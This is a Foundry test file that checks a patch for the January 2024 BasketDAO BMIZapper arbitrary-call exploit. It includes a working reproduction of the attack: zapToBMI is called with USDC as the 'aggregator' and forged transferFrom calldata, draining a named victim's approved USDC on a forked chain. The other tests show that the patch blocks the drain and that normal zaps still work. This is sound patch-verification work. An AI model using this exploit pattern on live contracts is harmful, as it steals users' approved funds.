// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the BasketDAO BMIZapper (Jan 2024) arbitrary-call drain.
//
// The fix (patch/fix.diff): _primitiveToBMI() requires `_aggregator` to be the 0x Exchange
// Proxy or the 1inch v3 router (the list BasketDAO's own RebalancingV6 module enforces)
// before it forwards `_aggregatorData`. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/BMIZapper.sol) compiled with
// the on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2024-01-Bmizapper_exp --match-path test/Bmizapper_patch.sol -vv

interface IZapper {
    function zapToBMI(
        address _from,
        uint256 _amount,
        address _fromUnderlying,
        uint256 _fromUnderlyingAmount,
        uint256 _minBMIRecv,
        address[] calldata _bmiConstituents,
        uint256[] calldata _bmiConstituentsWeightings,
        address _aggregator,
        bytes calldata _aggregatorData,
        bool refundDust
    ) external returns (uint256);
}

interface IToken {
    function balanceOf(address) external view returns (uint256);
    function allowance(address, address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
}

/// Stand-in for an aggregator router at the allowlisted 1inch address (the sparse fork state
/// has no code there): pulls the approved input from the caller, pays out from its own balance.
contract MockAggregator {
    function swap(address tokenIn, uint256 amountIn, address tokenOut, uint256 amountOut) external {
        require(IToken(tokenIn).transferFrom(msg.sender, address(this), amountIn), "in");
        require(IToken(tokenOut).transfer(msg.sender, amountOut), "out");
    }
}

contract BmizapperPatchTest is Test {
    IZapper constant ZAPPER = IZapper(0x4622aFF8E521A444C9301dA0efD05f6b482221b8);
    IToken constant USDC = IToken(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48);
    IToken constant BUSD = IToken(0x4Fabb145d64652a948d72533023f6E7A623C7C53);
    address constant VICTIM = 0x07d7685bECB1a72a1Cf614b4067419334C9f1b4d;
    address constant ONE_INCH = 0x11111112542D85B3EF69AE05771c2dCCff4fAa26; // allowlisted by the patch
    string constant PATCHED_RUNTIME = "patch/runtime/0x4622aff8e521a444c9301da0efd05f6b482221b8.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 19_029_290 - 1);
        vm.label(address(ZAPPER), "BMIZapper");
        vm.label(address(USDC), "USDC");
        vm.label(address(BUSD), "BUSD");
        vm.label(VICTIM, "Victim");
    }

    function _applyPatch() internal {
        vm.etch(address(ZAPPER), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _weights() internal pure returns (uint256[] memory w) {
        w = new uint256[](1);
        w[0] = 1e18;
    }

    /// The DeFiHackLabs attack from test/Bmizapper_exp.sol: USDC as the "aggregator",
    /// a forged transferFrom(victim, attacker, victimBalance) as its calldata.
    function _attackData() internal view returns (bytes memory) {
        return abi.encodeWithSignature(
            "transferFrom(address,address,uint256)", VICTIM, address(this), USDC.balanceOf(VICTIM)
        );
    }

    function _attack(bytes memory data) internal {
        ZAPPER.zapToBMI(address(BUSD), 0, address(0), 0, 0, new address[](0), _weights(), address(USDC), data, true);
    }

    /// Control: the unpatched zapper spends the victim's allowance (same call, same fork block).
    function test_vulnerable_drainsApprovedVictim() public {
        uint256 victimBefore = USDC.balanceOf(VICTIM);
        _attack(_attackData());
        emit log_named_decimal_uint("vulnerable: victim USDC after", USDC.balanceOf(VICTIM), 6);
        emit log_named_decimal_uint("vulnerable: attacker USDC after", USDC.balanceOf(address(this)), 6);
        assertEq(victimBefore, 114_146_247_097, "victim balance at the fork block");
        assertEq(USDC.balanceOf(VICTIM), 0, "victim drained");
        assertEq(USDC.balanceOf(address(this)), victimBefore, "attacker got it all");
    }

    /// The patched zapper: the same call reverts at the aggregator check; nothing moves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 victimBefore = USDC.balanceOf(VICTIM);
        uint256 allowanceBefore = USDC.allowance(VICTIM, address(ZAPPER));
        bytes memory data = _attackData(); // built before expectRevert (it reads balanceOf)
        vm.expectRevert(bytes("!aggregator"));
        _attack(data);
        emit log_named_decimal_uint("patched: victim USDC after", USDC.balanceOf(VICTIM), 6);
        emit log_named_decimal_uint("patched: attacker USDC after", USDC.balanceOf(address(this)), 6);
        assertEq(USDC.balanceOf(VICTIM), victimBefore, "victim keeps its USDC");
        assertEq(USDC.balanceOf(address(this)), 0, "attacker gets nothing");
        assertEq(USDC.allowance(VICTIM, address(ZAPPER)), allowanceBefore, "allowance untouched");
    }

    /// A non-USDC stable still zaps through an allowlisted aggregator: the swap call runs and
    /// the USDC it returns is refunded to the user (no BMI constituents chosen).
    function test_patched_allowlistedAggregatorSwapStillWorks() public {
        _applyPatch();
        vm.etch(ONE_INCH, type(MockAggregator).runtimeCode);
        deal(address(USDC), ONE_INCH, 1_000e6);

        address user = makeAddr("user");
        deal(address(BUSD), user, 1_000e18);
        vm.startPrank(user);
        BUSD.approve(address(ZAPPER), 1_000e18);
        bytes memory swapData =
            abi.encodeCall(MockAggregator.swap, (address(BUSD), 1_000e18, address(USDC), 999e6));
        ZAPPER.zapToBMI(address(BUSD), 1_000e18, address(0), 0, 0, new address[](0), _weights(), ONE_INCH, swapData, true);
        vm.stopPrank();

        emit log_named_decimal_uint("patched: user USDC after BUSD zap", USDC.balanceOf(user), 6);
        assertEq(BUSD.balanceOf(user), 0, "BUSD spent");
        assertEq(BUSD.balanceOf(ONE_INCH), 1_000e18, "aggregator received the BUSD");
        assertEq(USDC.balanceOf(user), 999e6, "swap output refunded to the user");
    }

    /// DAI/USDC/USDT zaps never reach the aggregator branch and keep working with
    /// `_aggregator = address(0)`, as every honest zap on this contract did.
    function test_patched_bareUsdcZapUnaffected() public {
        _applyPatch();
        address user = makeAddr("user");
        deal(address(USDC), user, 500e6);
        vm.startPrank(user);
        USDC.approve(address(ZAPPER), 500e6);
        ZAPPER.zapToBMI(address(USDC), 500e6, address(0), 0, 0, new address[](0), _weights(), address(0), "", true);
        vm.stopPrank();
        assertEq(USDC.balanceOf(user), 500e6, "USDC refunded in full");
        assertEq(USDC.balanceOf(address(ZAPPER)), 0, "nothing left in the zapper");
    }
}
